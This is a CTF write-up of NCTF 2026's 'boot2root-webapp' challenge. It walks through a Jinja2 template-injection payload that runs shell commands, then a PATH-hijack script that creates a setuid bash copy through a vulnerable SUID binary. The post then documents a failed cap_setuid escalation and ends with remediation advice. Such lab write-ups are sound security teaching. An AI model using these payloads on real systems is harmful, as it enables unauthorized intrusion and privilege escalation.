---
title: "NCTF 2026: boot2root-webapp (SSTI to SUID to capability)"
description: "From SSTI to SUID, then a missing capability: a chain two thirds complete, blocked at the end. Unsolved."
date: 2026-11-30 13:20:00 +0000
categories: [Writeups, NCTF 2026]
hidden: true
tags: [ctf, nctf, pwn]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | NCTF 2026 (Togo National CTF) |
| **Category** | Pwn / Boot2Root / Linux (hard, 500 pts) |
| **Flag** | `NCTF{...}` (only in `/root/flag`, mode 400) |
| **Status** | Unsolved (blocked by a likely infrastructure bug) |
| **Solved By** | **5KY11D01** |

---

![boot2root-webapp: overview](/assets/img/posts/nctf/nctf-boot2root-webapp-01-brief.svg){: .shadow .rounded-10 }


### boot2root-webapp write-up

"SnapNote": break into the app, escalate to root, read `/root/flag`. The intended chain is **SSTI to SUID to capability**. Steps 1 and 2 were validated; step 3 was blocked because the final `cap_setuid` capability was absent on the deployed instances (a probable infra issue).

> This write-up is honest about where it stopped. The attacker-side chain is complete; the last privilege hop failed on the infrastructure.
{: .prompt-warning }

#### Step 0: VPN and scan

The target `10.100.28.100` is reachable only over the team WireGuard VPN. A full port scan shows a single service:

```
8080/tcp open  http-proxy
```

#### Step 1: SSTI to RCE (become `www`)

`/preview` renders a note body as a server-side Jinja2 template. A basic template injection confirms it:

{% raw %}
```bash
curl -sk -G "http://10.100.28.100:8080/preview" --data-urlencode "note={{7*7}}"
# <div class='preview' style='padding:8px'>49</div>
```

The server computed `7*7`, so this is SSTI. A classic Jinja2 gadget reaches `os`:

```bash
curl -sk -G "http://10.100.28.100:8080/preview" \
  --data-urlencode "note={{ cycler.__init__.__globals__.os.popen('id').read() }}"
# uid=1001(www) gid=1001(www) groups=1001(www)
```
{% endraw %}

RCE confirmed as `www`. To avoid quoting nightmares, every command was base64-wrapped and run as `echo <b64>|base64 -d|sh`.

#### Step 2: SUID (become `svc`)

Searching for setuid binaries finds `/usr/local/bin/notebackup`, owned by `svc`:

```
-rwsr-xr-x 1 svc svc 16912 /usr/local/bin/notebackup
```

Its logic concatenates `argv[1]` into a shell command (command injection) and calls `tar` without an absolute path (PATH hijacking). Exploiting the PATH hijack, we drop a fake `tar` that makes a setuid-svc copy of bash:

```bash
mkdir -p /tmp/h
printf '#!/bin/sh\ncp /bin/bash /tmp/.sb\nchmod 4755 /tmp/.sb\n' > /tmp/h/tar
chmod +x /tmp/h/tar
PATH=/tmp/h:/usr/bin:/bin /usr/local/bin/notebackup x
/tmp/.sb -p -c "id"
# uid=1001(www) gid=1001(www) euid=1002(svc) groups=1001(www)
```

We now have `euid=svc`.

#### Step 3: capability to root (the wall)

The intended final hop: `/opt/maint/python3` (an exact copy of system Python) is mode `-rwxr-x---`, owned `root:svc`, and supposedly carries `cap_setuid+ep`. From `svc`, `setuid(0)` then read the flag. First we must become fully `svc` (ruid and gid, not just euid), since a non-root `setuid` only changes euid and the binary is group-gated:

```python
import os
os.setresuid(1002, 1002, 1002)
os.execvp("sg", ["sg", "svc", "-c", "id"])
# uid=1002(svc) gid=1002(svc) groups=1002(svc),1001(www)
```

Fully `svc`, we run the gated interpreter and try `setuid(0)`:

```
PermissionError: [Errno 1] Operation not permitted
```

Diagnosis: the capability is simply not on the file.

```
getcap -r / 2>/dev/null          -> (empty)
getxattr(.../python3, security.capability) -> ENODATA (no data available)
/proc/self/status: CapPrm=0  CapEff=0  CapBnd=...a80425fb  NoNewPrivs=0
```

`cap_setuid` is allowed in the bounding set, but the file has no `security.capability` attribute, so it never activates. Confirmed on three fresh instances. The most consistent hypothesis: the container runs on **overlayfs**, which does not always propagate `security.capability` from the lower (image) layer, so the capability "disappears" inside the container. It cannot be fixed from inside: setting a file capability needs `CAP_SETFCAP` (root), which is exactly what we are trying to gain.

#### The logic and the flaws

Three chained privilege/configuration flaws. (1) A Jinja2 **SSTI**: SnapNote renders a note body as a server-side template without isolation, giving RCE as `www`. (2) A badly-written **SUID binary** (`notebackup`, owned by `svc`): command injection plus a relative `tar` call (PATH hijack), moving `www` to `svc`. (3) A **file capability** `cap_setuid+ep` on a group-gated interpreter, meant to let `svc` do `setuid(0)`. The "clean" difficulty is the Unix subtlety: `setuid` vs `setresuid`, and acquiring the `svc` group via `sg` to run the gated interpreter.

#### How to fix every flaw

- **SSTI:** never render user input as a template. Use a sandboxed environment or, better, display text as escaped data only.
- **SUID `notebackup`:** do not build shell commands by concatenation; use `execve` with an argument array, call `tar` by absolute path, reset PATH and environment, validate arguments strictly, and drop privileges early. Ideally remove the setuid bit entirely.
- **Capability:** never grant `cap_setuid` to a general-purpose interpreter (Python); it is equivalent to granting root. If elevation is required, use a minimal audited dedicated binary, apply least privilege and `NoNewPrivs`.
- **Infra:** if the capability must exist, ensure the container storage preserves `security.capability` (avoid loss via overlayfs), otherwise the challenge is unsolvable, which is exactly what blocked this one.


![boot2root-webapp: exploit run](/assets/img/posts/nctf/nctf-boot2root-webapp-02-run.svg){: .shadow .rounded-10 }

---

*Challenge by **5KY11D01***
